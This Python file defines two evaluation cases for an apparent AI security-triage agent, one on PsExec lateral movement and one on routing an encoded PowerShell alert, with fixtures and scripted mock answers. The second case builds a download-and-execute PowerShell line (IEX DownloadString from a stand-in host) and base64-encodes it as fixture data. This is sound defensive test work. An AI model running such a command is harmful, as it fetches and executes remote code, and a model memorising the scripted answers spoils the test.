"""Phase 5 扩展的 Windows SOC 实战评测用例集（横向移动关联与自动剧本路由）。"""

from __future__ import annotations

import base64

from rove.evals.cases import EvalCase, EvalFixtureData, MockTurn
from rove.llm.base import ToolCall

_AUTO_PAYLOAD = "IEX (New-Object Net.WebClient).DownloadString('http://auto.eval.invalid/p.ps1')"
_AUTO_B64 = base64.b64encode(_AUTO_PAYLOAD.encode("utf-16le")).decode("ascii")

SOC_ADVANCED_CASES: tuple[EvalCase, ...] = (
    EvalCase(
        case_id="eval_lateral_movement_chain",
        title="横向移动跳板证据链研判（4624/4648/7045）",
        category="triage",
        description="串联网络登录 4624 Type 3、显式凭据 4648 与 PSEXESVC 7045 服务安装，还原横向移动跳板。",
        alert_id="eval_alert_lm_001",
        playbook="lateral_movement",
        max_steps=6,
        fixtures=EvalFixtureData(
            events=[
                {
                    "EventID": 4624,
                    "EventRecordID": 601,
                    "Computer": "WIN-SRV-20",
                    "SystemTime": "2026-12-25T09:00:00Z",
                    "TargetUserName": r"CORP\svc_deploy",
                    "IpAddress": "10.10.20.5",
                    "LogonType": "3",
                },
                {
                    "EventID": 4648,
                    "EventRecordID": 602,
                    "Computer": "WIN-SRV-20",
                    "SystemTime": "2026-12-25T09:01:00Z",
                    "SubjectUserName": r"CORP\svc_deploy",
                    "IpAddress": "10.10.20.5",
                },
                {
                    "EventID": 7045,
                    "EventRecordID": 603,
                    "Computer": "WIN-SRV-20",
                    "SystemTime": "2026-12-25T09:02:00Z",
                    "ServiceName": "PSEXESVC",
                    "ImagePath": r"C:\Windows\PSEXESVC.exe",
                },
            ],
            alerts=[
                {
                    "alert_id": "eval_alert_lm_001",
                    "ts": "2026-12-25T09:02:10Z",
                    "host": "WIN-SRV-20",
                    "rule_id": "sigma-lm-001",
                    "rule_title": "PsExec Lateral Movement Detected",
                    "severity": "high",
                    "command_line": r"C:\Windows\PSEXESVC.exe",
                }
            ],
        ),
        expected_tools=["correlate_lateral_movement", "get_host_timeline"],
        required_keywords=["10.10.20.5", "PSEXESVC", "横向|跳板|lateral"],
        mock_script=[
            MockTurn(tool_calls=[ToolCall(id="lm1", name="correlate_lateral_movement", raw_arguments='{"host":"WIN-SRV-20"}')]),
            MockTurn(tool_calls=[ToolCall(id="lm2", name="get_host_timeline", raw_arguments='{"host":"WIN-SRV-20","anchor_ts":"2026-12-25T09:01:00Z","window_minutes":10}')]),
            MockTurn(content="高危可疑：检测到源自 10.10.20.5 指向 WIN-SRV-20 的横向移动跳板，并伴随 PSEXESVC 远程服务安装。"),
        ],
    ),
    EvalCase(
        case_id="eval_auto_playbook_routing",
        title="自动剧本路由闭环研判（--playbook auto）",
        category="triage",
        description="使用 auto 路由识别混淆 PowerShell 告警并完成静态解码与离线 IOC 核查。",
        alert_id="eval_alert_auto_001",
        playbook="auto",
        max_steps=6,
        fixtures=EvalFixtureData(
            events=[
                {
                    "EventID": 1,
                    "EventRecordID": 604,
                    "Computer": "WIN-AUTO-21",
                    "UtcTime": "2026-12-25T09:10:00Z",
                    "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                    "CommandLine": f"powershell.exe -nop -enc {_AUTO_B64}",
                    "ProcessGuid": "{12121212-1212-1212-1212-121212121201}",
                }
            ],
            alerts=[
                {
                    "alert_id": "eval_alert_auto_001",
                    "ts": "2026-12-25T09:10:00Z",
                    "host": "WIN-AUTO-21",
                    "rule_id": "sigma-auto-001",
                    "rule_title": "Suspicious Encoded PowerShell",
                    "severity": "high",
                    "process_guid": "{12121212-1212-1212-1212-121212121201}",
                    "command_line": f"powershell.exe -nop -enc {_AUTO_B64}",
                }
            ],
            iocs=[
                {
                    "indicator": "auto.eval.invalid",
                    "ioc_type": "domain",
                    "threat_label": "synthetic-auto-dropper",
                    "confidence": "high",
                    "source": "eval-offline-feed",
                }
            ],
        ),
        expected_tools=["decode_command", "lookup_ioc"],
        required_keywords=["auto.eval.invalid", "downloadstring|下载|混淆"],
        mock_script=[
            MockTurn(tool_calls=[ToolCall(id="a1", name="decode_command", raw_arguments=f'{{"command":"powershell.exe -nop -enc {_AUTO_B64}"}}')]),
            MockTurn(tool_calls=[ToolCall(id="a2", name="lookup_ioc", raw_arguments='{"indicator":"auto.eval.invalid","ioc_type":"domain"}')]),
            MockTurn(content="高危可疑：自动路由至混淆 PowerShell 剧本，静态解码发现 DownloadString 指向离线 IOC 命中域名 auto.eval.invalid。"),
        ],
    ),
)
